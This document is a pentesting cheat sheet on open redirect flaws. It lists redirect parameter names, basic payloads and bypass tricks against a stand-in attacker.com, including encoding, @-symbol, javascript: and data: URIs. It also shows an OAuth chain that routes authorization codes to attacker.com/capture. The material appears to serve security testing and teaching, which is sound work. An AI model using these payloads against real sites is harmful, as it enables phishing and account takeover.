# 🔀 Open Redirect

## Overview

Open Redirect occurs when an application uses user-supplied input to redirect the user to an external URL without validation. While often rated low severity, it can be chained with OAuth flows or phishing attacks for critical impact.

---

## Common Parameter Names

```
?url=
?redirect=
?redirect_uri=
?return=
?returnUrl=
?returnTo=
?next=
?to=
?goto=
?dest=
?destination=
?redir=
?r=
?link=
?callback=
?continue=
?ref=
?forward=
?target=
```

---

## Basic Payloads

```
https://target.com/login?next=https://attacker.com
https://target.com/logout?redirect=//attacker.com
https://target.com/?url=https://attacker.com
```

---

## Bypass Techniques

### Protocol Variations

```
//attacker.com
////attacker.com
https://attacker.com
http://attacker.com
```

### Using `@` Symbol

```
https://target.com@attacker.com
https://target.com%40attacker.com
```

### URL Encoding

```
https://%61ttacker.com        (hex 'a')
https://attacker%2Ecom        (encoded dot)
https://attacker.com%2F       (encoded slash)
```

### Subdomain Tricks

```
https://attacker.com.target.com   (attacker owns attacker.com.target.com)
https://target.com.attacker.com   (attacker controls attacker.com)
```

### Whitelist Bypass (if domain is validated)

```
https://target.com\attacker.com
https://target.com/.attacker.com
https://target.com/redirect?to=https://target.com.attacker.com
```

### JavaScript Protocol

```
javascript:alert(document.location='https://attacker.com')
```

### Data URI

```
data:text/html,<script>window.location='https://attacker.com'</script>
```

---

## Chaining Open Redirect for High Impact

### OAuth Account Takeover

```
# If redirect_uri allows open redirect:
https://target.com/oauth/authorize?
  client_id=CLIENT_ID&
  response_type=code&
  redirect_uri=https://target.com/redirect?url=https://attacker.com/capture

# The OAuth code gets sent to attacker.com
```

### SSRF via Open Redirect

If backend uses the redirect URL to fetch resources, it may follow to internal services.

---

## Checklist

- [ ] Find all redirect parameters in the application
- [ ] Test with `//attacker.com` (protocol-relative)
- [ ] Test with `https://target.com@attacker.com`
- [ ] Test URL encoding bypasses
- [ ] Check OAuth `redirect_uri` for open redirect
- [ ] Chain with OAuth for account takeover PoC
- [ ] Check all login/logout flows for redirect params

---

## References

- [HackTricks - Open Redirect](https://book.hacktricks.xyz/pentesting-web/open-redirect)
- [PayloadsAllTheThings - Open Redirect](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Open%20Redirect)
- [PortSwigger - DOM-based Open Redirection](https://portswigger.net/web-security/dom-based/open-redirection)
